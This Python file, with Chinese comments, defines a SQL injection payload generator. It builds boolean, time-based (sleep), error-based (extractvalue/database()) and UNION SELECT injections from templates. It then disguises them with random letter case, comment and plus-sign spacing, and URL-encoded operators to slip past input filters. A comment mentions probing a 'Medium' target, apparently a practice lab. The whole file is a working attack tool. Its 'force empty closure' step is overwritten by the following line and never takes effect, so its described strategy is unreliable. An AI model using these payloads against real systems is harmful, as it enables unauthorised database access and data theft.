import random

class PayloadGenerator:
    def __init__(self):
        # 1. 种子库 (Seeds): 核心攻击逻辑
        self.logic_seeds = ["1=1", "1=2", "7=7", "sleep(3)", "extractvalue(1,concat(0x7e,database()))"]
        
        # 2. 语法结构模板 (Syntax Templates): 模拟语法树的生成路径
        # 模板格式: {闭合符} {逻辑操作符} {布尔逻辑/函数} {注释符}
        self.syntax_trees = [
            "{cl} {op} {seed} {cm}",
            "({cl}) {op} ({seed}) {cm}",
            "{cl} UNION SELECT {fields} {cm}"
        ]
        
        # 3. 变异因子池
        self.closures = ["'", "", ")", "')"]
        self.operators = ["AND", "OR", "XOR", "%26%26", "||"]
        self.comments = ["--%20", "%23", " -- ", "/*", "%23"]

    def _mutate_style(self, text):
        """变异算法：执行随机大小写和空白符混淆"""
        # 随机大小写变异 (Case Mutation)
        text = "".join(random.choice([c.upper(), c.lower()]) for c in text)
        
        # 随机空白符变异 (Space Mutation)
        if random.random() > 0.5:
            spaces = ["/**/", "+", "%20"]
            text = text.replace(" ", random.choice(spaces))
        return text

    def generate(self, count=20, target_hint=None):
        """
        自动化生成策略核心函数
        :param count: 生成数量
        :param target_hint: 针对性暗示（如已知是单引号闭合，则加强单引号生成）
        """
        payloads = set()
        
        while len(payloads) < count:
            # 策略：如果是探测 Medium，强制一部分 Payload 不带闭合符
            if random.random() > 0.5:
                cl = ""  # 强制为空，模拟数字型注入
            else:
                cl = random.choice(self.closures)

            # 步骤 A: 基于语法规则选择模板
            tree_tpl = random.choice(self.syntax_trees)
            
            # 步骤 B: 针对性选择闭合符 (如果已知目标类型)
            cl = target_hint if target_hint and random.random() > 0.3 else random.choice(self.closures)
            
            # 步骤 C: 填充种子与变异
            op = self._mutate_style(random.choice(self.operators))
            seed = random.choice(self.logic_seeds)
            cm = random.choice(self.comments)
            
            # 组装 Payload (符合 SQL 语法规整)
            p = tree_tpl.format(
                cl=cl, 
                op=op, 
                seed=seed, 
                fields="1,2,3,4", 
                cm=cm
            )
            
            payloads.add(p)
            
        return list(payloads)

# 测试代码
if __name__ == "__main__":
    gen = PayloadGenerator()
    for i, p in enumerate(gen.generate(5)):
        print(f"Payload {i+1}: {p}")